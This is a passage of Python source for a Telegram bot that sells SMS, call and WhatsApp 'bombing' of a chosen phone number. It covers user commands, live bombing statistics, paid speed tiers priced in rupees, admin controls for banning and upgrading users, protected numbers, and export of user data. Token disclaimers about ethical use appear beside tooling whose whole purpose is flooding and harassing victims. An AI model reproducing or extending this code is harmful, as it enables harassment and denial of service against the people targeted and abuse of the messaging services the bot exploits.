        f"Format: CountryCode + Number (without +)\n\n"
        f"⚠️ RESPONSIBLE USAGE:\n"
        f"• Emergency numbers are PROTECTED\n"
        f"• Use ethically\n"
        f"• Violators will be banned\n\n"
        f"👨‍💻 Developer: {BOT_DEVELOPER}",
        parse_mode=ParseMode.HTML
    )
    
    user_states[chat_id] = {'waiting_for_number': True}

async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    stopped = False
    for session_id, session in list(active_sessions.items()):
        if session.get('chat_id') == chat_id:
            session['active'] = False
            stopped = True
    
    if stopped:
        await update.message.reply_text("⏹️ Stopped all active bombing sessions")
    else:
        await update.message.reply_text("❌ No active sessions found")

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    active_count = db.get_active_session_count(chat_id)
    user = db.get_user(chat_id)
    is_admin = db.is_admin(chat_id)
    
    max_sessions = ADMIN_MAX_SESSIONS if is_admin else USER_MAX_SESSIONS
    
    text = f"📊 Session Status\n\n"
    text += f"Active sessions: {active_count}/{max_sessions}\n"
    
    if chat_id in [s.get('chat_id') for s in active_sessions.values()]:
        text += f"\nActive bombing:\n"
        for session_id, session in active_sessions.items():
            if session.get('chat_id') == chat_id:
                text += f"• Target: {session.get('target')}\n"
                text += f"  Requests: {session.get('requests_sent', 0):,}\n"
                text += f"  📞 Call: {session.get('call_requests', 0):,} (✅ {session.get('call_success', 0)})\n"
                text += f"  📱 SMS: {session.get('sms_requests', 0):,} (✅ {session.get('sms_success', 0)})\n"
                text += f"  💬 WhatsApp: {session.get('whatsapp_requests', 0):,} (✅ {session.get('whatsapp_success', 0)})\n"
    
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def myaccount_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    user = update.effective_user
    
    if update.callback_query:
        await update.callback_query.answer()
        message = update.callback_query.message
    else:
        message = update.message
    
    is_member = await check_channel_membership(user.id, context)
    if not is_member:
        keyboard = [
            [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await message.reply_text(
            f"⚠️ ACCESS DENIED\n\nJoin required channel: {FORCE_JOIN_CHANNEL}",
            reply_markup=reply_markup, parse_mode=ParseMode.HTML
        )
        return
    
    await log_action(context, user.id, user.username, user.first_name, "My Account command")
    
    user_data = db.get_user(chat_id)
    if not user_data:
        await message.reply_text("❌ User not found. Please /start first.")
        return
    
    is_admin = db.is_admin(chat_id)
    joined_date = db.format_joined_date(user_data['created_at'])
    expiry_text = db.format_plan_expiry(user_data['plan_expiry'])
    plan_config = PLANS.get(user_data['plan'], PLANS['free'])
    
    text = f"""
👤 USER PROFILE

{plan_config['color']} ACCOUNT STATUS
🆔 ID: {user_data['chat_id']}
👤 Username: @{user_data['username'] if user_data['username'] else 'N/A'}
📛 Name: {user_data['first_name']}
📅 Joined: {joined_date}
👑 Admin: {'Yes' if is_admin else 'No'}

🎯 BOMBING STATS
💣 Total Sessions: {user_data['bomb_count']}
📊 Total Requests: {user_data.get('total_requests_sent', 0):,}
✅ Success Rate: {(user_data.get('total_successful', 0)/max(1, user_data.get('total_requests_sent', 1))*100):.1f}%

{plan_config['emoji']} CURRENT PLAN
📊 Plan: {plan_config['name']}
⚡ Max Speed: {plan_config['max_speed']} reqs/sec
⏰ Expiry: {expiry_text}

👨‍💻 Developer: {BOT_DEVELOPER}
📢 Channel: {FORCE_JOIN_CHANNEL}
"""
    
    keyboard = [
        [InlineKeyboardButton("💰 UPGRADE PLAN", callback_data="buy_premium"),
         InlineKeyboardButton("💣 LAUNCH BOMBING", callback_data="start_bombing")],
        [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await message.reply_text(text, reply_markup=reply_markup, parse_mode=ParseMode.HTML)

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    chat_id = update.effective_chat.id
    
    if update.callback_query:
        await update.callback_query.answer()
        message = update.callback_query.message
    else:
        message = update.message
    
    is_member = await check_channel_membership(user.id, context)
    if not is_member:
        keyboard = [
            [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await message.reply_text(
            f"⚠️ ACCESS DENIED\n\nJoin required channel: {FORCE_JOIN_CHANNEL}",
            reply_markup=reply_markup, parse_mode=ParseMode.HTML
        )
        return
    
    is_admin = db.is_admin(chat_id)
    
    help_text = f"""
🆘 HELP & INSTRUCTIONS

🎯 HOW TO USE:
1. Join channel: {FORCE_JOIN_CHANNEL}
2. Click "LAUNCH BOMBING" or use /bomb
3. Enter target phone number
4. Bot automatically distributes:
   • 📞 60% Call APIs
   • 📱 20% SMS APIs
   • 💬 20% WhatsApp APIs
5. Use STOP button or /stop anytime

📋 COMMANDS:
/start - Start the bot
/bomb - Start bombing session
/stop - Stop active bombing
/status - Check session status
/myaccount - Your account info
/help - Show this help message

⚠️ IMPORTANT DISCLAIMER:
• Use responsibly and ethically
• Do NOT target emergency numbers
• Bot owner is NOT responsible for misuse
• Violators will be permanently banned

👨‍💻 Developer: {BOT_DEVELOPER}
📢 Channel: {FORCE_JOIN_CHANNEL}
"""
    
    if is_admin:
        help_text += f"""
🛠 ADMIN COMMANDS:
/admin - Show admin panel
/users - List all users
/ban <user_id> - Ban user
/unban <user_id> - Unban user
/upgrade <user_id> <plan> <days> - Upgrade user plan
/downgrade <user_id> - Downgrade user to free plan
/protect <add|remove|list> [number] - Manage protected numbers
/broadcast <message> - Send broadcast to all users
/export - Export users data (CSV/JSON/ZIP)
/export_users - Export users to CSV
/export_json - Export users to JSON
/apistats - View API statistics
/reloadapis - Reload APIs from file
/logs - View recent admin logs
"""
    
    await message.reply_text(help_text, parse_mode=ParseMode.HTML)

# ==================== ADMIN COMMANDS ====================
async def admin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ You are not authorized to use admin commands.")
        return
    
    await log_action(context, chat_id, update.effective_user.username, update.effective_user.first_name, "/admin command")
    
    # Gather statistics
    user_counts = db.get_users_count()
    total_requests = db.get_total_requests_stats()
    active_sessions_count = len(active_sessions)
    total_api_calls = sum(len(apis['call'].get(cc, [])) for cc in apis['call'])
    total_sms_apis = sum(len(apis['sms'].get(cc, [])) for cc in apis['sms'])
    total_wa_apis = sum(len(apis['whatsapp'].get(cc, [])) for cc in apis['whatsapp'])
    
    # Calculate success rate
    success_rate = (total_requests['success'] / max(1, total_requests['total'])) * 100
    
    # Get recent admin logs
    recent_logs = db.get_admin_logs(5)
    
    uptime = time.time() - start_time
    uptime_days = int(uptime // 86400)
    uptime_hours = int((uptime % 86400) // 3600)
    uptime_mins = int((uptime % 3600) // 60)
    
    text = f"""
╔════════════════════════════════╗
║      🛠 ADMIN CONTROL PANEL     ║
╚════════════════════════════════╝

📊 SYSTEM STATISTICS
────────────────────
👥 Total Users: {user_counts['total']}
   • Free: {user_counts['free']}
   • Premium: {user_counts['premium']}
   • Ultra: {user_counts['ultra']}
   • Admins: {user_counts['admins']}
   • Banned: {user_counts['banned']}

🔄 ACTIVE SESSIONS
────────────────────
• Total Active: {active_sessions_count}
• User Max: {USER_MAX_SESSIONS} | Admin Max: {ADMIN_MAX_SESSIONS}

📈 BOMBING STATISTICS
────────────────────
• Total Requests: {total_requests['total']:,}
• Successful: {total_requests['success']:,}
• Success Rate: {success_rate:.1f}%
• Protected Numbers: {len(protected_numbers)}

🌐 API CONFIGURATION
────────────────────
• Call APIs: {total_api_calls}
• SMS APIs: {total_sms_apis}
• WhatsApp APIs: {total_wa_apis}
• Priority: CALL {CALL_PRIORITY}% | SMS {SMS_PRIORITY}% | WA {WHATSAPP_PRIORITY}%

⚙️ SPEED CONFIGURATION
────────────────────
• Free: {FREE_SPEED} reqs/sec
• Premium: MAX {PREMIUM_MAX_SPEED} reqs/sec
• Ultra: MAX {ULTRA_MAX_SPEED} reqs/sec
• Concurrent: Free:{CONCURRENT_REQUESTS_FREE} | Premium:{CONCURRENT_REQUESTS_PREMIUM} | Ultra:{CONCURRENT_REQUESTS_ULTRA}

⏰ SYSTEM UPTIME
────────────────────
• {uptime_days}d {uptime_hours}h {uptime_mins}m
• Version: {BOT_VERSION}

📋 RECENT ADMIN ACTIONS
────────────────────"""
    
    for log in recent_logs:
        action = log['action'][:15]
        details = log['details'][:20] if log['details'] else '-'
        text += f"\n• {action}: {details}"

    text += f"""

👨‍💻 AVAILABLE ADMIN COMMANDS:
────────────────────
👥 USER MANAGEMENT:
  /users - List all users
  /ban [id] - Ban user
  /unban [id] - Unban user
  /upgrade [id] [plan] [days] - Upgrade user
  /downgrade [id] - Downgrade to free

🛡️ PROTECTION:
  /protect add [number] - Protect number
  /protect remove [number] - Remove protection
  /protect list - List protected numbers

📤 EXPORT:
  /export - Export users (CSV/JSON/ZIP)
  /export_users - Quick CSV export
  /export_json - Quick JSON export

📢 BROADCAST:
  /broadcast [message] - Send to all users

📊 API MANAGEMENT:
  /apistats - View API statistics
  /reloadapis - Reload APIs from file

📋 LOGS:
  /logs - View recent admin logs

👨‍💻 Developer: {BOT_DEVELOPER}
"""
    
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    users = db.get_all_users()
    
    text = f"👥 Total Users: {len(users)}\n\n"
    
    for user in users[:15]:
        is_admin = "👑" if user.get('is_admin') else "👤"
        banned = "❌" if user.get('is_banned') else "✅"
        plan_emoji = "🆓" if user['plan'] == 'free' else "💎" if user['plan'] == 'premium' else "🔥"
        
        text += f"{is_admin} {plan_emoji} {user['first_name']}\n"
        text += f"  ID: {user['chat_id']}\n"
        text += f"  Plan: {user['plan'].upper()}\n"
        text += f"  Bombed: {user['bomb_count']}\n"
        text += f"  Status: {banned}\n"
        text += f"  ──────────────────\n"
    
    if len(users) > 15:
        text += f"\n... and {len(users) - 15} more users"
    
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def ban_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /ban <user_id>")
        return
    
    try:
        target_id = int(context.args[0])
        
        # Check if trying to ban admin
        if db.is_admin(target_id):
            await update.message.reply_text("❌ Cannot ban another admin!")
            return
        
        db.ban_user(target_id)
        db.log_admin_action(chat_id, "ban", target_id)
        await update.message.reply_text(f"✅ Banned user {target_id}", parse_mode=ParseMode.HTML)
        
        # Try to notify user
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text="❌ You have been banned from using this bot."
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID")

async def unban_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /unban <user_id>")
        return
    
    try:
        target_id = int(context.args[0])
        db.unban_user(target_id)
        db.log_admin_action(chat_id, "unban", target_id)
        await update.message.reply_text(f"✅ Unbanned user {target_id}", parse_mode=ParseMode.HTML)
        
        # Try to notify user
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text="✅ You have been unbanned. You can now use the bot again."
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID")

async def upgrade_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    if len(context.args) < 2:
        await update.message.reply_text("Usage: /upgrade <user_id> <plan> [days]")
        return
    
    try:
        target_id = int(context.args[0])
        plan = context.args[1].lower()
        days = int(context.args[2]) if len(context.args) > 2 else 30
        
        if plan not in ['free', 'premium', 'ultra']:
            await update.message.reply_text("❌ Plan must be free, premium, or ultra")
            return
        
        # Check if upgrading admin (just a note)
        is_target_admin = db.is_admin(target_id)
        
        db.update_user_plan_duration(target_id, plan, days)
        db.log_admin_action(chat_id, "upgrade", target_id, f"{plan} {days}days")
        
        plan_emoji = "🆓" if plan == 'free' else "💎" if plan == 'premium' else "🔥"
        await update.message.reply_text(
            f"✅ Upgraded user {target_id} to {plan_emoji} {plan.upper()} for {days} days\n"
            f"{'Note: User is also an admin' if is_target_admin else ''}",
            parse_mode=ParseMode.HTML
        )
        
        # Try to notify user
        try:
            expiry_text = db.format_plan_expiry(db.get_user(target_id)['plan_expiry'])
            await context.bot.send_message(
                chat_id=target_id,
                text=f"✨ Your plan has been upgraded!\n\n"
                     f"📊 New Plan: {plan_emoji} {plan.upper()}\n"
                     f"⏰ Duration: {days} days\n"
                     f"📅 Expires: {expiry_text}"
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("❌ Invalid ID or days")

async def downgrade_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Downgrade user to free plan"""
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /downgrade <user_id>")
        return
    
    try:
        target_id = int(context.args[0])
        
        # Check if downgrading admin
        if db.is_admin(target_id):
            await update.message.reply_text("❌ Cannot downgrade an admin!")
            return
        
        db.update_user_plan_duration(target_id, 'free', 36500)  # 100 years
        db.log_admin_action(chat_id, "downgrade", target_id, "to free")
        
        await update.message.reply_text(f"✅ Downgraded user {target_id} to FREE plan", parse_mode=ParseMode.HTML)
        
        # Try to notify user
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text="📊 Your plan has been downgraded to FREE tier."
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID")

async def protect_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /protect <add/remove/list> [number]")
        return
    
    action = context.args[0].lower()
    
    if action == "list":
        if not protected_numbers:
            await update.message.reply_text("📋 No protected numbers")
        else:
            text = "🛡️ Protected Numbers:\n\n"
            for num in protected_numbers:
                text += f"• {num}\n"
            text += f"\nTotal: {len(protected_numbers)}"
            await update.message.reply_text(text, parse_mode=ParseMode.HTML)
    
    elif action in ["add", "remove"]:
        if len(context.args) < 2:
            await update.message.reply_text(f"Usage: /protect {action} <number>")
            return
        
        number = context.args[1]
        
        if action == "add":
            protected_numbers.add(number)
            db.log_admin_action(chat_id, "protect_add", details=number)
            await update.message.reply_text(f"✅ Protected: {number}", parse_mode=ParseMode.HTML)
        else:
            protected_numbers.discard(number)
            db.log_admin_action(chat_id, "protect_remove", details=number)
            await update.message.reply_text(f"✅ Unprotected: {number}", parse_mode=ParseMode.HTML)

async def broadcast_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /broadcast <message>")
        return
    
    message = " ".join(context.args)
    users = db.get_all_users()
    
    preview = f"""
📢 BROADCAST PREVIEW

Message:
{message}

Recipients: {len(users)} users

Type YES to confirm or anything else to cancel.
"""
    
    await update.message.reply_text(preview)
    broadcast_messages[chat_id] = message

async def logs_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """View recent admin logs"""
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ Admin only")
        return
    
    logs = db.get_admin_logs(20)
    
    if not logs:
        await update.message.reply_text("📋 No admin logs found.")
        return
    
    text = "📋 RECENT ADMIN LOGS\n\n"
    
    for log in logs[:15]:
        timestamp = log['timestamp'][:16] if log['timestamp'] else 'Unknown'
        admin = log.get('admin_username', str(log['admin_id']))[:10]
        action = log['action']
        target = log['target_user'] if log['target_user'] else '-'
        details = log['details'][:20] if log['details'] else '-'
        
        text += f"[{timestamp}] {admin}\n"
        text += f"  {action} | Target: {target}\n"
        text += f"  {details}\n"
        text += f"  ──────────────────\n"
    
    await update.message.reply_text(text[:4000], parse_mode=ParseMode.HTML)

# ==================== EXPORT FEATURE (ADMIN ONLY) ====================
async def export_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Export users data in various formats - Admin only"""
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ This command is only available for administrators.")
        return
    
    keyboard = [
        [InlineKeyboardButton("📊 Export to CSV", callback_data="export_csv")],
        [InlineKeyboardButton("📋 Export to JSON", callback_data="export_json")],
        [InlineKeyboardButton("📦 Export All (ZIP)", callback_data="export_zip")],
        [InlineKeyboardButton("❌ Cancel", callback_data="export_cancel")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "📤 *Export Users Data*\n\n"
        "Choose export format:",
        reply_markup=reply_markup,
        parse_mode=ParseMode.MARKDOWN
    )

async def export_users_csv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Export users data to CSV"""
    chat_id = update.effective_chat.id
    
    try:
        users = db.get_all_users()
        
        # Create CSV in memory
        output = io.StringIO()
        csv_writer = csv.writer(output)
        
        # Write headers
        csv_writer.writerow([
            'User ID', 'Username', 'First Name', 'Last Name', 'Plan', 
            'Bomb Count', 'Total Requests', 'Total Successful', 'Success Rate %',
            'Is Admin', 'Is Banned', 'Joined Date', 'Plan Expiry'
        ])
        
        # Write user data
        for user in users:
            success_rate = (user.get('total_successful', 0) / max(1, user.get('total_requests_sent', 1))) * 100
            csv_writer.writerow([
                user['chat_id'],
                user.get('username', 'N/A'),
                user.get('first_name', 'N/A'),
                user.get('last_name', 'N/A'),
                user.get('plan', 'free').upper(),
                user.get('bomb_count', 0),
                user.get('total_requests_sent', 0),
                user.get('total_successful', 0),
                f"{success_rate:.2f}",
                'Yes' if user.get('is_admin') else 'No',
                'Yes' if user.get('is_banned') else 'No',
                user.get('created_at', 'N/A'),
                user.get('plan_expiry', 'N/A')
            ])
        
        # Send the CSV file
        output.seek(0)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        await context.bot.send_document(
            chat_id=chat_id,
            document=io.BytesIO(output.getvalue().encode('utf-8')),
            filename=f"users_export_{timestamp}.csv",
            caption=f"📊 Users Export - {timestamp}\nTotal Users: {len(users)}"
        )
        
        db.log_admin_action(chat_id, "export_csv", details=f"Exported {len(users)} users")
        
    except Exception as e:
        logger.error(f"CSV Export error: {e}")
        await context.bot.send_message(chat_id=chat_id, text=f"❌ Error exporting to CSV: {str(e)[:100]}")

async def export_users_json(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Export users data to JSON"""
    chat_id = update.effective_chat.id
    
    try:
        users = db.get_all_users()
        
        # Prepare data for JSON export
        export_data = {
            "export_date": datetime.now().isoformat(),
            "total_users": len(users),
            "users": []
        }
        
        for user in users:
            success_rate = (user.get('total_successful', 0) / max(1, user.get('total_requests_sent', 1))) * 100
            user_data = {
                "chat_id": user['chat_id'],
                "username": user.get('username', 'N/A'),
                "first_name": user.get('first_name', 'N/A'),
                "last_name": user.get('last_name', 'N/A'),
                "plan": user.get('plan', 'free'),
                "bomb_count": user.get('bomb_count', 0),
                "total_requests": user.get('total_requests_sent', 0),
                "total_successful": user.get('total_successful', 0),
                "success_rate": round(success_rate, 2),
                "is_admin": bool(user.get('is_admin')),
                "is_banned": bool(user.get('is_banned')),
                "joined_date": user.get('created_at', 'N/A'),
                "plan_expiry": user.get('plan_expiry', 'N/A')
            }
            export_data["users"].append(user_data)
        
        # Send JSON file
        json_output = json.dumps(export_data, indent=2, ensure_ascii=False)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        await context.bot.send_document(
            chat_id=chat_id,
            document=io.BytesIO(json_output.encode('utf-8')),
            filename=f"users_export_{timestamp}.json",
            caption=f"📋 Users JSON Export - {timestamp}\nTotal Users: {len(users)}"
        )
        
        db.log_admin_action(chat_id, "export_json", details=f"Exported {len(users)} users")
        
    except Exception as e:
        logger.error(f"JSON Export error: {e}")
        await context.bot.send_message(chat_id=chat_id, text=f"❌ Error exporting to JSON: {str(e)[:100]}")

async def export_all_zip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Export all data as ZIP file (users CSV + JSON + summary)"""
    chat_id = update.effective_chat.id
    
    try:
        users = db.get_all_users()
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        # Create ZIP file in memory
        zip_buffer = io.BytesIO()
        
        with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zip_file:
            
            # Add CSV export
            csv_output = io.StringIO()
            csv_writer = csv.writer(csv_output)
            csv_writer.writerow(['User ID', 'Username', 'First Name', 'Last Name', 'Plan', 'Bomb Count', 'Total Requests', 'Total Successful', 'Success Rate %', 'Is Admin', 'Is Banned', 'Joined Date', 'Plan Expiry'])
            
            for user in users:
                success_rate = (user.get('total_successful', 0) / max(1, user.get('total_requests_sent', 1))) * 100
                csv_writer.writerow([
                    user['chat_id'], user.get('username', 'N/A'), user.get('first_name', 'N/A'),
                    user.get('last_name', 'N/A'), user.get('plan', 'free').upper(),
                    user.get('bomb_count', 0), user.get('total_requests_sent', 0),
                    user.get('total_successful', 0), f"{success_rate:.2f}",
                    'Yes' if user.get('is_admin') else 'No',
                    'Yes' if user.get('is_banned') else 'No',
                    user.get('created_at', 'N/A'), user.get('plan_expiry', 'N/A')
                ])
            
            zip_file.writestr(f"users_export_{timestamp}.csv", csv_output.getvalue().encode('utf-8'))
            
            # Add JSON export
            export_data = {
                "export_date": datetime.now().isoformat(),
                "total_users": len(users),
                "users": []
            }
            
            for user in users:
                success_rate = (user.get('total_successful', 0) / max(1, user.get('total_requests_sent', 1))) * 100
                user_data = {
                    "chat_id": user['chat_id'], "username": user.get('username', 'N/A'),
                    "first_name": user.get('first_name', 'N/A'), "last_name": user.get('last_name', 'N/A'),
                    "plan": user.get('plan', 'free'), "bomb_count": user.get('bomb_count', 0),
                    "total_requests": user.get('total_requests_sent', 0),
                    "total_successful": user.get('total_successful', 0),
                    "success_rate": round(success_rate, 2),
                    "is_admin": bool(user.get('is_admin')), "is_banned": bool(user.get('is_banned')),
                    "joined_date": user.get('created_at', 'N/A'), "plan_expiry": user.get('plan_expiry', 'N/A')
                }
                export_data["users"].append(user_data)
            
            zip_file.writestr(f"users_export_{timestamp}.json", json.dumps(export_data, indent=2, ensure_ascii=False).encode('utf-8'))
            
            # Add API stats export
            api_stats = db.get_api_stats()
            api_data = {
                "export_date": datetime.now().isoformat(),
                "api_stats": api_stats
            }
            zip_file.writestr(f"api_stats_{timestamp}.json", json.dumps(api_data, indent=2).encode('utf-8'))
            
            # Add summary text file
            user_counts = db.get_users_count()
            total_requests = db.get_total_requests_stats()
            
            summary = f"""
DATABASE EXPORT SUMMARY
=======================
Export Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
Total Users: {len(users)}

PLAN DISTRIBUTION:
• Free: {user_counts.get('free', 0)} users
• Premium: {user_counts.get('premium', 0)} users
• Ultra: {user_counts.get('ultra', 0)} users

ADMIN STATS:
• Total Admins: {user_counts.get('admins', 0)}
• Banned Users: {user_counts.get('banned', 0)}

TOTAL STATISTICS:
• Total Bombing Sessions: {sum(u.get('bomb_count', 0) for u in users)}
• Total Requests Sent: {total_requests.get('total', 0):,}
• Total Successful: {total_requests.get('success', 0):,}
• Overall Success Rate: {(total_requests.get('success', 0)/max(1, total_requests.get('total', 1))*100):.1f}%

ACTIVE SESSIONS: {len(active_sessions)}
PROTECTED NUMBERS: {len(protected_numbers)}
"""
            zip_file.writestr("summary.txt", summary)
        
        # Send ZIP file
        zip_buffer.seek(0)
        await context.bot.send_document(
            chat_id=chat_id,
            document=zip_buffer,
            filename=f"full_export_{timestamp}.zip",
            caption=f"📦 Complete Database Export - {timestamp}\nTotal Users: {len(users)}"
        )
        
        db.log_admin_action(chat_id, "export_zip", details=f"Exported {len(users)} users")
        
    except Exception as e:
        logger.error(f"ZIP Export error: {e}")
        await context.bot.send_message(chat_id=chat_id, text=f"❌ Error creating ZIP export: {str(e)[:100]}")

async def export_users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Quick export users to CSV"""
    await export_users_csv(update, context)

async def export_json_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Quick export users to JSON"""
    await export_users_json(update, context)

# ==================== API STATS COMMAND (ADMIN ONLY) ====================
async def apistats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ This command is only available for administrators.")
        return
    
    try:
        stats = db.get_api_stats(25)
        
        if not stats:
            await update.message.reply_text("📊 No API statistics available yet.")
            return
        
        text = "📊 API PERFORMANCE STATISTICS\n\n"
        
        # Calculate totals
        total_attempts = sum(s['total_attempts'] for s in stats)
        total_success = sum(s['total_success'] for s in stats)
        overall_rate = (total_success / max(1, total_attempts)) * 100
        
        text += f"📈 Overall Success Rate: {overall_rate:.1f}%\n"
        text += f"📨 Total Attempts: {total_attempts:,}\n"
        text += f"✅ Total Success: {total_success:,}\n\n"
        text += "TOP PERFORMING APIS:\n"
        text += "────────────────────\n"
        
        for stat in stats[:15]:
            success_rate = (stat['total_success'] / max(1, stat['total_attempts'])) * 100
            type_emoji = "📞" if stat['api_type'] == 'call' else "📱" if stat['api_type'] == 'sms' else "💬"
            
            bar_length = int(success_rate / 10)
            bar = "█" * bar_length + "░" * (10 - bar_length)
            
            text += f"{type_emoji} {stat['api_name'][:15]}\n"
            text += f"  {bar} {success_rate:.1f}%\n"
            text += f"  Attempts: {stat['total_attempts']:,}\n"
            text += f"  ──────────────────\n"
        
        await update.message.reply_text(text[:4000], parse_mode=ParseMode.HTML)
    except Exception as e:
        logger.error(f"Error in apistats_command: {e}")
        await update.message.reply_text("❌ Error fetching API statistics.")

# ==================== RELOAD APIS COMMAND (ADMIN ONLY) ====================
async def reloadapis_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not db.is_admin(chat_id):
        await update.message.reply_text("❌ This command is only available for administrators.")
        return
    
    await update.message.reply_text("🔄 Reloading APIs from configuration...")
    success = await load_apis_from_file()
    
    if success:
        call_count = sum(len(apis['call'].get(cc, [])) for cc in apis['call'])
        sms_count = sum(len(apis['sms'].get(cc, [])) for cc in apis['sms'])
        whatsapp_count = sum(len(apis['whatsapp'].get(cc, [])) for cc in apis['whatsapp'])
        
        await update.message.reply_text(
            f"✅ APIs Reloaded Successfully\n\n"
            f"📞 Call APIs: {call_count}\n"
            f"📱 SMS APIs: {sms_count}\n"
            f"💬 WhatsApp APIs: {whatsapp_count}\n\n"
            f"🌍 Supported countries: {', '.join(apis['call'].keys())}",
            parse_mode=ParseMode.HTML
        )
        
        db.log_admin_action(chat_id, "reload_apis", details=f"Calls: {call_count}, SMS: {sms_count}, WA: {whatsapp_count}")
    else:
        await update.message.reply_text("❌ Failed to reload APIs. Check configuration file.")

# ==================== CALLBACK HANDLER ====================
async def callback_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    data = query.data
    chat_id = query.message.chat_id
    
    if data == "start_bombing":
        mock_update = type('MockUpdate', (), {
            'effective_user': query.from_user,
            'effective_chat': type('MockChat', (), {'id': chat_id})(),
            'callback_query': query,
            'message': query.message
        })()
        
        await bomb_command(mock_update, context)
    
    elif data == "buy_premium":
        premium_text = f"""
💰 PREMIUM PLANS & PRICING

{PLANS['free']['emoji']} {PLANS['free']['name']}
• ⏱️ {PLANS['free']['bombing_duration']}
• ⚡ {PLANS['free']['speed']} reqs/sec
• 🔢 {PLANS['free']['concurrent']} threads
• 💰 {PLANS['free']['price']}

{PLANS['premium']['emoji']} {PLANS['premium']['name']}
• ⏱️ {PLANS['premium']['bombing_duration']}
• ⚡ MAX {PLANS['premium']['max_speed']} reqs/sec
• 🔢 {PLANS['premium']['concurrent']} threads
• 💰 1 day: ₹29
• 💰 1 month: ₹139
• 💰 3 months: ₹319
• 💰 6 months: ₹519
• 💰 12 months: ₹1029

{PLANS['ultra']['emoji']} {PLANS['ultra']['name']}
• ⏱️ {PLANS['ultra']['bombing_duration']}
• ⚡ MAX {PLANS['ultra']['max_speed']} reqs/sec
• 🔢 {PLANS['ultra']['concurrent']} threads
• 💰 1 month: ₹239
• 💰 3 months: ₹319
• 💰 6 months: ₹519
• 💰 12 months: ₹1029

Priority Distribution:
• 📞 CALL: {CALL_PRIORITY}%
• 📱 SMS: {SMS_PRIORITY}%
• 💬 WHATSAPP: {WHATSAPP_PRIORITY}%

📞 CONTACT ADMIN TO PURCHASE:
{BOT_DEVELOPER}

💎 ALL PLANS INCLUDE:
• 📞 Call APIs ({CALL_PRIORITY}% priority)
• 📱 SMS APIs ({SMS_PRIORITY}% priority)
• 💬 WhatsApp APIs ({WHATSAPP_PRIORITY}% priority)
• 📊 Live tracking
• ⚡ Multi-threading optimization

📢 Channel: {FORCE_JOIN_CHANNEL}
👨‍💻 Developer: {BOT_DEVELOPER}
"""
        
        keyboard = [
